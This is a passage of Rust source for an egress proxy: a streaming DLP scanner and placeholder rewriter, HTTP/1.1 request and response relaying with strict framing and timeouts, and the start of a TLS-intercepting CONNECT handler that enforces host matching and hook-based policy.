/// Sliding-window anti-exfiltration DLP scanner maintaining a `max_needle_len - 1` holdback tail
/// so a forbidden placeholder split across 64 KiB chunk boundaries is ALWAYS caught BEFORE a
/// single matched byte leaves the host NIC.
struct StreamingDlpScanner {
    blocked_needles: Vec<Vec<u8>>,
    holdback: usize,
    buf: Vec<u8>,
}

impl StreamingDlpScanner {
    fn new(blocked_needles: Vec<Vec<u8>>) -> Self {
        let needles: Vec<Vec<u8>> = blocked_needles
            .into_iter()
            .filter(|n| !n.is_empty())
            .collect();
        let max_len = needles.iter().map(Vec::len).max().unwrap_or(0);
        let holdback = max_len.saturating_sub(1);
        Self {
            blocked_needles: needles,
            holdback,
            buf: Vec::with_capacity(BODY_READ_CHUNK_BYTES + holdback),
        }
    }

    /// Appends `chunk`, scans `[tail || chunk]` against all `blocked_needles`, and returns the
    /// number of leading safe bytes flushable upstream (`Ok(flush_len)`) or the matched needle
    /// (`Err(matched_needle)`) BEFORE any matched byte is written upstream.
    fn scan_chunk(&mut self, chunk: &[u8]) -> std::result::Result<usize, &[u8]> {
        self.buf.extend_from_slice(chunk);
        for needle in &self.blocked_needles {
            if find_subslice(&self.buf, needle).is_some() {
                return Err(needle.as_slice());
            }
        }
        Ok(self.buf.len().saturating_sub(self.holdback))
    }

    fn flushable(&self, len: usize) -> &[u8] {
        &self.buf[..len]
    }

    fn consume(&mut self, len: usize) {
        if len > 0 {
            self.buf.drain(..len);
        }
    }

    /// Returns remaining safe holdback tail bytes at body EOF (already scanned and clean).
    fn finish(&mut self) -> &[u8] {
        &self.buf
    }
}

/// Sliding-window streaming placeholder rewriter with concurrent DLP needle blocking and strict
/// output byte cap, maintaining `holdback = max(replacement_needles, blocked_needles) - 1`.
struct StreamingBodyRewriter {
    replacements: Vec<(Vec<u8>, Vec<u8>)>,
    blocked_needles: Vec<Vec<u8>>,
    first_byte_table: [bool; 256],
    holdback: usize,
    max_output_bytes: usize,
    total_output_bytes: usize,
    replacements_applied: usize,
    pending: Vec<u8>,
    out_scratch: Vec<u8>,
}

impl StreamingBodyRewriter {
    fn new(
        replacements: Vec<(Vec<u8>, Vec<u8>)>,
        blocked_needles: Vec<Vec<u8>>,
        max_output_bytes: usize,
    ) -> Self {
        let replacements: Vec<(Vec<u8>, Vec<u8>)> = replacements
            .into_iter()
            .filter(|(n, _)| !n.is_empty())
            .collect();
        let blocked_needles: Vec<Vec<u8>> = blocked_needles
            .into_iter()
            .filter(|n| !n.is_empty())
            .collect();
        let mut first_byte_table = [false; 256];
        let mut max_len = 0usize;
        for (needle, _) in &replacements {
            first_byte_table[needle[0] as usize] = true;
            max_len = max_len.max(needle.len());
        }
        for needle in &blocked_needles {
            max_len = max_len.max(needle.len());
        }
        let holdback = max_len.saturating_sub(1);
        Self {
            replacements,
            blocked_needles,
            first_byte_table,
            holdback,
            max_output_bytes,
            total_output_bytes: 0,
            replacements_applied: 0,
            pending: Vec::with_capacity(BODY_READ_CHUNK_BYTES + holdback),
            out_scratch: Vec::with_capacity(BODY_READ_CHUNK_BYTES),
        }
    }

    fn process_chunk(
        &mut self,
        chunk: &[u8],
        is_eof: bool,
        target_host: &str,
    ) -> std::result::Result<&[u8], (EgressDeny, Option<Vec<u8>>)> {
        self.pending.extend_from_slice(chunk);

        // Scan original bytes for blocked DLP needles FIRST before performing any substitution.
        for needle in &self.blocked_needles {
            if find_subslice(&self.pending, needle).is_some() {
                return Err((
                    EgressDeny::DlpBlocked {
                        reason: format!(
                            "secret exfiltration attempt blocked: unauthorized secret placeholder targeted host '{target_host}'"
                        ),
                    },
                    Some(needle.clone()),
                ));
            }
        }

        let safe_limit = if is_eof {
            self.pending.len()
        } else {
            self.pending.len().saturating_sub(self.holdback)
        };

        self.out_scratch.clear();
        let mut pos = 0usize;
        while pos < safe_limit {
            let mut scan = pos;
            while scan < safe_limit && !self.first_byte_table[self.pending[scan] as usize] {
                scan += 1;
            }
            if scan > pos {
                let literal_len = scan - pos;
                let projected = self
                    .total_output_bytes
                    .checked_add(self.out_scratch.len())
                    .and_then(|n| n.checked_add(literal_len));
                if projected.is_none_or(|n| n > self.max_output_bytes) {
                    return Err((
                        EgressDeny::LimitExceeded {
                            reason: format!(
                                "egress secret substitution rejected: expanded streaming request body exceeds limit ({} bytes)",
                                self.max_output_bytes
                            ),
                        },
                        None,
                    ));
                }
                self.out_scratch.extend_from_slice(&self.pending[pos..scan]);
                pos = scan;
                if pos >= safe_limit {
                    break;
                }
            }

            let rest = &self.pending[pos..];
            let mut matched = None;
            for (needle, replacement) in &self.replacements {
                if rest.starts_with(needle) {
                    matched = Some((needle.len(), replacement.as_slice()));
                    break;
                }
            }
            if let Some((nlen, repl)) = matched {
                if !is_eof && pos + nlen > safe_limit {
                    // Never advance or drain past `safe_limit`: hold back this match until
                    // enough trailing bytes arrive so blocked DLP needles spanning the tail
                    // boundary cannot be split across a premature drain.
                    break;
                }
                let projected = self
                    .total_output_bytes
                    .checked_add(self.out_scratch.len())
                    .and_then(|n| n.checked_add(repl.len()));
                if projected.is_none_or(|n| n > self.max_output_bytes) {
                    return Err((
                        EgressDeny::LimitExceeded {
                            reason: format!(
                                "egress secret substitution rejected: expanded streaming request body exceeds limit ({} bytes)",
                                self.max_output_bytes
                            ),
                        },
                        None,
                    ));
                }
                self.out_scratch.extend_from_slice(repl);
                self.replacements_applied += 1;
                pos += nlen;
            } else {
                let projected = self
                    .total_output_bytes
                    .checked_add(self.out_scratch.len())
                    .and_then(|n| n.checked_add(1));
                if projected.is_none_or(|n| n > self.max_output_bytes) {
                    return Err((
                        EgressDeny::LimitExceeded {
                            reason: format!(
                                "egress secret substitution rejected: expanded streaming request body exceeds limit ({} bytes)",
                                self.max_output_bytes
                            ),
                        },
                        None,
                    ));
                }
                self.out_scratch.push(self.pending[pos]);
                pos += 1;
            }
        }

        self.total_output_bytes += self.out_scratch.len();
        self.pending.drain(..pos);
        Ok(&self.out_scratch)
    }

    fn replacements_applied(&self) -> usize {
        self.replacements_applied
    }
}

enum StreamBodyError {
    ClientMalformed,
    Timeout,
    UpstreamIo,
    Aborted {
        deny: EgressDeny,
        matched_needle: Option<Vec<u8>>,
    },
}

enum ActiveStreamEngine {
    Passthrough,
    DlpOnly(StreamingDlpScanner),
    Rewrite(Box<StreamingBodyRewriter>),
}

async fn write_upstream_body_slice<U: AsyncWrite + Unpin>(
    upstream: &mut U,
    data: &[u8],
    emit_chunked: bool,
    idle_timeout: Duration,
    tunnel_deadline: Instant,
) -> std::result::Result<(), StreamBodyError> {
    if data.is_empty() {
        return Ok(());
    }
    let Some(wt) = step_timeout(idle_timeout, tunnel_deadline) else {
        return Err(StreamBodyError::Timeout);
    };
    let res = tokio::time::timeout(wt, async {
        if emit_chunked {
            let hdr = format!("{:x}\r\n", data.len());
            upstream.write_all(hdr.as_bytes()).await?;
            upstream.write_all(data).await?;
            upstream.write_all(b"\r\n").await?;
        } else {
            upstream.write_all(data).await?;
        }
        Ok::<(), std::io::Error>(())
    })
    .await;
    match res {
        Ok(Ok(())) => Ok(()),
        Ok(Err(_)) => Err(StreamBodyError::UpstreamIo),
        Err(_) => Err(StreamBodyError::Timeout),
    }
}

async fn feed_stream_engine<U: AsyncWrite + Unpin>(
    engine: &mut ActiveStreamEngine,
    chunk: &[u8],
    target_host: &str,
    upstream: &mut U,
    emit_chunked: bool,
    idle_timeout: Duration,
    tunnel_deadline: Instant,
) -> std::result::Result<(), StreamBodyError> {
    match engine {
        ActiveStreamEngine::Passthrough => {
            write_upstream_body_slice(upstream, chunk, emit_chunked, idle_timeout, tunnel_deadline)
                .await
        }
        ActiveStreamEngine::DlpOnly(scanner) => {
            let flush_len = match scanner.scan_chunk(chunk) {
                Ok(n) => n,
                Err(matched) => {
                    return Err(StreamBodyError::Aborted {
                        deny: EgressDeny::DlpBlocked {
                            reason: format!(
                                "secret exfiltration attempt blocked: unauthorized secret placeholder targeted host '{target_host}'"
                            ),
                        },
                        matched_needle: Some(matched.to_vec()),
                    });
                }
            };
            if flush_len > 0 {
                write_upstream_body_slice(
                    upstream,
                    scanner.flushable(flush_len),
                    emit_chunked,
                    idle_timeout,
                    tunnel_deadline,
                )
                .await?;
                scanner.consume(flush_len);
            }
            Ok(())
        }
        ActiveStreamEngine::Rewrite(rewriter) => {
            let out_bytes = match rewriter.process_chunk(chunk, false, target_host) {
                Ok(bytes) => bytes,
                Err((deny, matched_needle)) => {
                    return Err(StreamBodyError::Aborted {
                        deny,
                        matched_needle,
                    });
                }
            };
            write_upstream_body_slice(
                upstream,
                out_bytes,
                emit_chunked,
                idle_timeout,
                tunnel_deadline,
            )
            .await
        }
    }
}

/// Relays an HTTP/1.1 request body in bounded 64 KiB chunks with strict framing
/// (`Content-Length` or RFC 9112 chunked decoding) and inline DLP / rewriting.
#[allow(clippy::too_many_arguments)]
async fn stream_framed_request_body<C, U>(
    reader: &mut BufReader<C>,
    upstream: &mut U,
    incoming_framing: IncomingBodyFraming,
    outbound_framing: OutboundBodyFraming,
    mode: BodyInspectionMode,
    target_host: &str,
    idle_timeout: Duration,
    tunnel_deadline: Instant,
) -> std::result::Result<usize, StreamBodyError>
where
    C: AsyncRead + Unpin,
    U: AsyncWrite + Unpin,
{
    let emit_chunked = matches!(outbound_framing, OutboundBodyFraming::Chunked);
    let mut engine = match mode {
        BodyInspectionMode::StreamPassthrough => ActiveStreamEngine::Passthrough,
        BodyInspectionMode::StreamScanDlpOnly { blocked_needles } => {
            ActiveStreamEngine::DlpOnly(StreamingDlpScanner::new(blocked_needles))
        }
        BodyInspectionMode::StreamRewrite {
            replacements,
            blocked_needles,
            max_output_bytes,
        } => ActiveStreamEngine::Rewrite(Box::new(StreamingBodyRewriter::new(
            replacements,
            blocked_needles,
            max_output_bytes,
        ))),
        BodyInspectionMode::Buffered => ActiveStreamEngine::Passthrough,
    };

    match incoming_framing {
        IncomingBodyFraming::None => {}
        IncomingBodyFraming::ContentLength(mut remaining) => {
            let mut buf = vec![0u8; BODY_READ_CHUNK_BYTES];
            while remaining > 0 {
                let Some(rt) = step_timeout(idle_timeout, tunnel_deadline) else {
                    return Err(StreamBodyError::Timeout);
                };
                let want = remaining.min(buf.len() as u64) as usize;
                let n = match tokio::time::timeout(rt, reader.read(&mut buf[..want])).await {
                    Ok(Ok(0)) | Ok(Err(_)) => return Err(StreamBodyError::ClientMalformed),
                    Ok(Ok(n)) => n,
                    Err(_) => return Err(StreamBodyError::Timeout),
                };
                feed_stream_engine(
                    &mut engine,
                    &buf[..n],
                    target_host,
                    upstream,
                    emit_chunked,
                    idle_timeout,
                    tunnel_deadline,
                )
                .await?;
                remaining -= n as u64;
            }
        }
        IncomingBodyFraming::Chunked => {
            let mut buf = vec![0u8; BODY_READ_CHUNK_BYTES];
            loop {
                let Some(rt) = step_timeout(idle_timeout, tunnel_deadline) else {
                    return Err(StreamBodyError::Timeout);
                };
                let size_line =
                    match tokio::time::timeout(rt, read_line_bounded(reader, MAX_CHUNK_LINE_BYTES))
                        .await
                    {
                        Ok(Ok(Some(line))) => line,
                        Ok(_) => return Err(StreamBodyError::ClientMalformed),
                        Err(_) => return Err(StreamBodyError::Timeout),
                    };
                let mut chunk_rem = parse_chunk_size_line(&size_line)
                    .map_err(|_| StreamBodyError::ClientMalformed)?;
                if chunk_rem == 0 {
                    let mut trailer_bytes = 0usize;
                    loop {
                        let Some(tt) = step_timeout(idle_timeout, tunnel_deadline) else {
                            return Err(StreamBodyError::Timeout);
                        };
                        let rem = MAX_TRAILER_BYTES.saturating_sub(trailer_bytes);
                        if rem == 0 {
                            return Err(StreamBodyError::ClientMalformed);
                        }
                        let trailer =
                            match tokio::time::timeout(tt, read_line_bounded(reader, rem)).await {
                                Ok(Ok(Some(line))) => line,
                                Ok(_) => return Err(StreamBodyError::ClientMalformed),
                                Err(_) => return Err(StreamBodyError::Timeout),
                            };
                        if !trailer.ends_with("\r\n") {
                            return Err(StreamBodyError::ClientMalformed);
                        }
                        trailer_bytes = trailer_bytes.saturating_add(trailer.len());
                        if trailer == "\r\n" {
                            break;
                        }
                    }
                    break;
                }
                while chunk_rem > 0 {
                    let Some(rt) = step_timeout(idle_timeout, tunnel_deadline) else {
                        return Err(StreamBodyError::Timeout);
                    };
                    let want = chunk_rem.min(buf.len());
                    let n = match tokio::time::timeout(rt, reader.read(&mut buf[..want])).await {
                        Ok(Ok(0)) | Ok(Err(_)) => return Err(StreamBodyError::ClientMalformed),
                        Ok(Ok(n)) => n,
                        Err(_) => return Err(StreamBodyError::Timeout),
                    };
                    feed_stream_engine(
                        &mut engine,
                        &buf[..n],
                        target_host,
                        upstream,
                        emit_chunked,
                        idle_timeout,
                        tunnel_deadline,
                    )
                    .await?;
                    chunk_rem -= n;
                }
                let Some(rt) = step_timeout(idle_timeout, tunnel_deadline) else {
                    return Err(StreamBodyError::Timeout);
                };
                let mut crlf = [0u8; 2];
                match tokio::time::timeout(rt, reader.read_exact(&mut crlf)).await {
                    Ok(Ok(_)) if crlf == *b"\r\n" => {}
                    Ok(_) => return Err(StreamBodyError::ClientMalformed),
                    Err(_) => return Err(StreamBodyError::Timeout),
                }
            }
        }
    }

    // Flush remaining holdback bytes at body EOF.
    let replacements_applied = match &mut engine {
        ActiveStreamEngine::Passthrough => 0,
        ActiveStreamEngine::DlpOnly(scanner) => {
            let tail = scanner.finish();
            if !tail.is_empty() {
                write_upstream_body_slice(
                    upstream,
                    tail,
                    emit_chunked,
                    idle_timeout,
                    tunnel_deadline,
                )
                .await?;
            }
            0
        }
        ActiveStreamEngine::Rewrite(rewriter) => {
            let final_bytes = match rewriter.process_chunk(&[], true, target_host) {
                Ok(bytes) => bytes,
                Err((deny, matched_needle)) => {
                    return Err(StreamBodyError::Aborted {
                        deny,
                        matched_needle,
                    });
                }
            };
            if !final_bytes.is_empty() {
                write_upstream_body_slice(
                    upstream,
                    final_bytes,
                    emit_chunked,
                    idle_timeout,
                    tunnel_deadline,
                )
                .await?;
            }
            rewriter.replacements_applied()
        }
    };

    if emit_chunked {
        let Some(wt) = step_timeout(idle_timeout, tunnel_deadline) else {
            return Err(StreamBodyError::Timeout);
        };
        match tokio::time::timeout(wt, upstream.write_all(b"0\r\n\r\n")).await {
            Ok(Ok(())) => {}
            Ok(Err(_)) => return Err(StreamBodyError::UpstreamIo),
            Err(_) => return Err(StreamBodyError::Timeout),
        }
    }

    let Some(ft) = step_timeout(idle_timeout, tunnel_deadline) else {
        return Err(StreamBodyError::Timeout);
    };
    match tokio::time::timeout(ft, upstream.flush()).await {
        Ok(Ok(())) => Ok(replacements_applied),
        Ok(Err(_)) => Err(StreamBodyError::UpstreamIo),
        Err(_) => Err(StreamBodyError::Timeout),
    }
}

fn determine_streaming_outbound_framing(
    incoming: IncomingBodyFraming,
    mode: &BodyInspectionMode,
) -> OutboundBodyFraming {
    match (incoming, mode) {
        (IncomingBodyFraming::None, _) => OutboundBodyFraming::None,
        (IncomingBodyFraming::ContentLength(0), _) => OutboundBodyFraming::ContentLength(0),
        (IncomingBodyFraming::ContentLength(len), BodyInspectionMode::StreamRewrite { .. })
            if len > 0 =>
        {
            OutboundBodyFraming::Chunked
        }
        (IncomingBodyFraming::Chunked, _) => OutboundBodyFraming::Chunked,
        (IncomingBodyFraming::ContentLength(len), _) => OutboundBodyFraming::ContentLength(len),
    }
}

enum ResponseBodyFraming {
    None,
    ContentLength(u64),
    Chunked,
    UntilEof,
}

fn step_timeout(idle_timeout: Duration, tunnel_deadline: Instant) -> Option<Duration> {
    let rem = tunnel_deadline.checked_duration_since(Instant::now())?;
    if rem.is_zero() {
        return None;
    }
    Some(idle_timeout.min(rem))
}

async fn write_all_timed<W: AsyncWrite + Unpin>(
    writer: &mut W,
    buf: &[u8],
    idle_timeout: Duration,
    tunnel_deadline: Instant,
) -> std::io::Result<()> {
    let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
        return Err(std::io::Error::new(
            std::io::ErrorKind::TimedOut,
            "egress proxy write deadline exceeded",
        ));
    };
    match tokio::time::timeout(t, writer.write_all(buf)).await {
        Ok(res) => res,
        Err(_) => Err(std::io::Error::new(
            std::io::ErrorKind::TimedOut,
            "egress proxy write timed out",
        )),
    }
}

async fn flush_timed<W: AsyncWrite + Unpin>(
    writer: &mut W,
    idle_timeout: Duration,
    tunnel_deadline: Instant,
) -> std::io::Result<()> {
    let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
        return Err(std::io::Error::new(
            std::io::ErrorKind::TimedOut,
            "egress proxy flush deadline exceeded",
        ));
    };
    match tokio::time::timeout(t, writer.flush()).await {
        Ok(res) => res,
        Err(_) => Err(std::io::Error::new(
            std::io::ErrorKind::TimedOut,
            "egress proxy flush timed out",
        )),
    }
}

async fn send_bad_gateway_timed<W: AsyncWrite + Unpin>(
    writer: &mut W,
    idle_timeout: Duration,
    tunnel_deadline: Instant,
) -> std::io::Result<()> {
    write_all_timed(
        writer,
        b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
        idle_timeout,
        tunnel_deadline,
    )
    .await?;
    flush_timed(writer, idle_timeout, tunnel_deadline).await
}

fn parse_response_status_line(status_line: &str) -> Option<u16> {
    if status_line.contains('\r') || status_line.contains('\n') || status_line.contains('\0') {
        return None;
    }
    let mut parts = status_line.split_whitespace();
    let version = parts.next()?;
    if !is_valid_http_version(version) {
        return None;
    }
    let code_str = parts.next()?;
    if code_str.len() != 3 || !code_str.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let code: u16 = code_str.parse().ok()?;
    if (100..=599).contains(&code) {
        Some(code)
    } else {
        None
    }
}

async fn relay_http1_response<U, C>(
    upstream: U,
    client: &mut C,
    request_method: &str,
    client_wants_close: bool,
    idle_timeout: Duration,
    tunnel_deadline: Instant,
) -> std::io::Result<bool>
where
    U: AsyncRead + AsyncWrite + Unpin,
    C: AsyncWrite + Unpin,
{
    let mut up_reader = BufReader::new(upstream);
    loop {
        let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
            return Ok(false);
        };
        let header_lines = match tokio::time::timeout(t, read_header_lines(&mut up_reader)).await {
            Ok(Ok(Some(l))) => l,
            Ok(Ok(None)) => return Ok(false),
            Ok(Err(e)) if e.kind() == std::io::ErrorKind::InvalidData => {
                let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
                return Ok(false);
            }
            _ => return Ok(false),
        };
        let Some(first_line) = header_lines.first() else {
            let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
            return Ok(false);
        };
        let status_line = strip_single_line_ending(first_line);
        let Some(status_code) = parse_response_status_line(status_line) else {
            let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
            return Ok(false);
        };

        // Forward 1xx informational responses (except 101 Switching Protocols) and read the final response.
        if (100..=199).contains(&status_code) && status_code != 101 {
            for hdr in &header_lines[1..] {
                if parse_client_header_line(hdr).is_err() {
                    let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
                    return Ok(false);
                }
            }
            for line in &header_lines {
                write_all_timed(client, line.as_bytes(), idle_timeout, tunnel_deadline).await?;
            }
            write_all_timed(client, b"\r\n", idle_timeout, tunnel_deadline).await?;
            flush_timed(client, idle_timeout, tunnel_deadline).await?;
            continue;
        }

        let mut resp_content_len: Option<u64> = None;
        let mut resp_chunked = false;
        let mut parsed_resp_headers: Vec<(&str, &str)> = Vec::with_capacity(header_lines.len());
        for hdr in &header_lines[1..] {
            let Ok((k, v)) = parse_client_header_line(hdr) else {
                let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
                return Ok(false);
            };
            let lk = k.to_ascii_lowercase();
            if lk == "content-length" {
                let Ok(n) = parse_strict_content_length(v) else {
                    let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
                    return Ok(false);
                };
                if let Some(prev) = resp_content_len
                    && prev != n
                {
                    let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
                    return Ok(false);
                }
                resp_content_len = Some(n);
            } else if lk == "transfer-encoding" {
                if resp_chunked || validate_chunked_only_te(v).is_err() {
                    let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
                    return Ok(false);
                }
                resp_chunked = true;
            }
            parsed_resp_headers.push((k, v));
        }

        // RFC 9112 §6.3: reject upstream responses containing BOTH Content-Length and Transfer-Encoding.
        if resp_content_len.is_some() && resp_chunked {
            let _ = send_bad_gateway_timed(client, idle_timeout, tunnel_deadline).await;
            return Ok(false);
        }

        let framing = if request_method.eq_ignore_ascii_case("HEAD")
            || status_code == 204
            || status_code == 304
        {
            ResponseBodyFraming::None
        } else if resp_chunked {
            ResponseBodyFraming::Chunked
        } else if let Some(n) = resp_content_len {
            ResponseBodyFraming::ContentLength(n)
        } else {
            ResponseBodyFraming::UntilEof
        };

        let keep_alive = !client_wants_close && !matches!(framing, ResponseBodyFraming::UntilEof);

        let mut out_hdrs = String::new();
        out_hdrs.push_str(status_line);
        out_hdrs.push_str("\r\n");
        for (k, v) in &parsed_resp_headers {
            if k.eq_ignore_ascii_case("connection") {
                continue;
            }
            out_hdrs.push_str(k);
            out_hdrs.push_str(": ");
            out_hdrs.push_str(v);
            out_hdrs.push_str("\r\n");
        }
        if keep_alive {
            out_hdrs.push_str("Connection: keep-alive\r\n\r\n");
        } else {
            out_hdrs.push_str("Connection: close\r\n\r\n");
        }
        write_all_timed(client, out_hdrs.as_bytes(), idle_timeout, tunnel_deadline).await?;

        match framing {
            ResponseBodyFraming::None => {
                flush_timed(client, idle_timeout, tunnel_deadline).await?;
                return Ok(keep_alive);
            }
            ResponseBodyFraming::ContentLength(mut remaining) => {
                let mut buf = [0u8; 8192];
                while remaining > 0 {
                    let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
                        return Ok(false);
                    };
                    let want = (remaining as usize).min(buf.len());
                    let n = match tokio::time::timeout(t, up_reader.read(&mut buf[..want])).await {
                        Ok(Ok(0)) | Ok(Err(_)) | Err(_) => return Ok(false),
                        Ok(Ok(n)) => n,
                    };
                    write_all_timed(client, &buf[..n], idle_timeout, tunnel_deadline).await?;
                    remaining -= n as u64;
                }
                flush_timed(client, idle_timeout, tunnel_deadline).await?;
                return Ok(keep_alive);
            }
            ResponseBodyFraming::Chunked => {
                let mut buf = [0u8; 8192];
                loop {
                    let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
                        return Ok(false);
                    };
                    let size_line = match tokio::time::timeout(
                        t,
                        read_line_bounded(&mut up_reader, MAX_CHUNK_LINE_BYTES),
                    )
                    .await
                    {
                        Ok(Ok(Some(line))) => line,
                        _ => return Ok(false),
                    };
                    let Ok(mut chunk_rem) = parse_chunk_size_line(&size_line) else {
                        return Ok(false);
                    };
                    write_all_timed(client, size_line.as_bytes(), idle_timeout, tunnel_deadline)
                        .await?;
                    if chunk_rem == 0 {
                        let mut trailer_bytes = 0usize;
                        loop {
                            let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
                                return Ok(false);
                            };
                            let rem = MAX_TRAILER_BYTES.saturating_sub(trailer_bytes);
                            if rem == 0 {
                                return Ok(false);
                            }
                            let trailer = match tokio::time::timeout(
                                t,
                                read_line_bounded(&mut up_reader, rem),
                            )
                            .await
                            {
                                Ok(Ok(Some(line))) => line,
                                _ => return Ok(false),
                            };
                            if !trailer.ends_with("\r\n") {
                                return Ok(false);
                            }
                            trailer_bytes = trailer_bytes.saturating_add(trailer.len());
                            write_all_timed(
                                client,
                                trailer.as_bytes(),
                                idle_timeout,
                                tunnel_deadline,
                            )
                            .await?;
                            if trailer == "\r\n" {
                                break;
                            }
                        }
                        flush_timed(client, idle_timeout, tunnel_deadline).await?;
                        return Ok(keep_alive);
                    }
                    while chunk_rem > 0 {
                        let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
                            return Ok(false);
                        };
                        let want = chunk_rem.min(buf.len());
                        let rn =
                            match tokio::time::timeout(t, up_reader.read(&mut buf[..want])).await {
                                Ok(Ok(0)) | Ok(Err(_)) | Err(_) => return Ok(false),
                                Ok(Ok(rn)) => rn,
                            };
                        write_all_timed(client, &buf[..rn], idle_timeout, tunnel_deadline).await?;
                        chunk_rem -= rn;
                    }
                    let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
                        return Ok(false);
                    };
                    let mut crlf = [0u8; 2];
                    match tokio::time::timeout(t, up_reader.read_exact(&mut crlf)).await {
                        Ok(Ok(_)) if crlf == *b"\r\n" => {
                            write_all_timed(client, &crlf, idle_timeout, tunnel_deadline).await?;
                        }
                        _ => return Ok(false),
                    }
                    flush_timed(client, idle_timeout, tunnel_deadline).await?;
                }
            }
            ResponseBodyFraming::UntilEof => {
                let mut buf = [0u8; 8192];
                loop {
                    let Some(t) = step_timeout(idle_timeout, tunnel_deadline) else {
                        return Ok(false);
                    };
                    match tokio::time::timeout(t, up_reader.read(&mut buf)).await {
                        Ok(Ok(0)) => {
                            flush_timed(client, idle_timeout, tunnel_deadline).await?;
                            return Ok(false);
                        }
                        Ok(Ok(n)) => {
                            write_all_timed(client, &buf[..n], idle_timeout, tunnel_deadline)
                                .await?;
                        }
                        _ => return Ok(false),
                    }
                }
            }
        }
    }
}

async fn handle_mitm_connect(
    mut client: TcpStream,
    buffered: Vec<u8>,
    connect_host: String,
    connect_port: u16,
    server_config: Arc<rustls::ServerConfig>,
    state: Arc<ProxyState>,
    tunnel_deadline: Instant,
) -> std::io::Result<()> {
    write_all_timed(
        &mut client,
        b"HTTP/1.1 200 Connection Established\r\n\r\n",
        state.idle_timeout,
        tunnel_deadline,
    )
    .await?;
    flush_timed(&mut client, state.idle_timeout, tunnel_deadline).await?;

    let prefixed = PrefixedStream::new(buffered, client);
    let Some(hs_timeout) = step_timeout(Duration::from_secs(CONNECT_TIMEOUT_SECS), tunnel_deadline)
    else {
        return Ok(());
    };
    let acceptor = TlsAcceptor::from(server_config);
    let tls_client = match tokio::time::timeout(hs_timeout, acceptor.accept(prefixed)).await {
        Ok(Ok(s)) => s,
        _ => return Ok(()),
    };

    let mut tls_reader = BufReader::new(tls_client);
    while let Some(hdr_timeout) = step_timeout(state.idle_timeout, tunnel_deadline) {
        let Some(lines) =
            (match tokio::time::timeout(hdr_timeout, read_header_lines(&mut tls_reader)).await {
                Ok(Ok(l)) => l,
                Ok(Err(e)) if e.kind() == std::io::ErrorKind::InvalidData => {
                    let _ = send_bad_request(tls_reader.get_mut()).await;
                    break;
                }
                _ => break,
            })
        else {
            break;
        };

        let Some(first_line) = lines.first() else {
            let _ = send_bad_request(tls_reader.get_mut()).await;
            break;
        };
        let raw_req_line = strip_single_line_ending(first_line);
        if raw_req_line.contains('\r') || raw_req_line.contains('\n') || raw_req_line.contains('\0')
        {
            let _ = send_bad_request(tls_reader.get_mut()).await;
            break;
        }
        let mut parts = raw_req_line.split_whitespace();
        let (Some(method), Some(raw_target), Some(version)) =
            (parts.next(), parts.next(), parts.next())
        else {
            let _ = send_bad_request(tls_reader.get_mut()).await;
            break;
        };
        if parts.next().is_some()
            || !is_valid_header_name(method)
            || !is_valid_http_version(version)
        {
            let _ = send_bad_request(tls_reader.get_mut()).await;
            break;
        }

        let path = if raw_target.starts_with('/') || raw_target == "*" {
            raw_target.to_string()
        } else if let Some(rest) = raw_target
            .strip_prefix("https://")
            .or_else(|| raw_target.strip_prefix("http://"))
        {
            let (authority, suffix_path) = match rest.find(['/', '?', '#']) {
                Some(idx) => {
                    let s = &rest[idx..];
                    let norm = if s.starts_with('/') {
                        s.to_string()
                    } else {
                        format!("/{s}")
                    };
                    (&rest[..idx], norm)
                }
                None => (rest, "/".to_string()),
            };
            let Some((uri_host, _)) = parse_authority(authority, connect_port) else {
                let _ = send_bad_request(tls_reader.get_mut()).await;
                break;
            };
            if !uri_host.eq_ignore_ascii_case(&connect_host) {
                state.record_policy_blocked(
                    &connect_host,
                    connect_port,
                    "request URI host does not match CONNECT authority",
                );
                let _ = send_forbidden(
                    tls_reader.get_mut(),
                    "request URI host does not match CONNECT authority",
                )
                .await;
                break;
            }
            suffix_path
        } else {
            let _ = send_bad_request(tls_reader.get_mut()).await;
            break;
        };

        if !is_valid_request_target(&path) {
            let _ = send_bad_request(tls_reader.get_mut()).await;
            break;
        }

        let Ok(meta) = parse_and_validate_headers(&lines[1..], version) else {
            let _ = send_bad_request(tls_reader.get_mut()).await;
            break;
        };

        let had_body = meta.is_chunked || meta.content_length.is_some();
        let mut headers = Vec::new();
        for (name, val) in &meta.headers {
            let lname = name.to_ascii_lowercase();
            if lname == "host"
                || is_standard_hop_by_hop_header(&lname)
                || meta.hop_by_hop.iter().any(|h| h == &lname)
                || (had_body && (lname == "content-length" || lname == "transfer-encoding"))
            {
                continue;
            }
            headers.push(((*name).to_string(), (*val).to_string()));
        }

        let active_hook = state.request_hook.read().ok().and_then(|g| g.clone());
        let hook_ctx = state.hook_context.read().ok().and_then(|g| g.clone());
        let original_target = path.clone();
        let client_expects_100 = headers_expect_100_continue(&meta.headers);

        let mut hdrs = EgressHttpHeaders {
            method: method.to_string(),
            target: path,
            host: connect_host.clone(),
            port: connect_port,
            headers,
            content_length: meta.content_length,
            chunked: meta.is_chunked,
            upgrade_tls: true,
        };

        let inspection_mode = if let Some(ref hook) = active_hook {
            match hook.on_http_headers(hook_ctx.as_deref(), &mut hdrs) {
                Ok(mode) => mode,
                Err(deny) => {
                    let _ = send_forbidden(
                        tls_reader.get_mut(),
                        &format!("egress request rejected: {deny}"),
                    )
                    .await;
                    break;
                }
            }
        } else {
            BodyInspectionMode::Buffered
        };

        if !matches!(inspection_mode, BodyInspectionMode::Buffered) {
            hdrs.host = normalize_fqdn_host(&hdrs.host).to_string();
            if hdrs.host.is_empty()
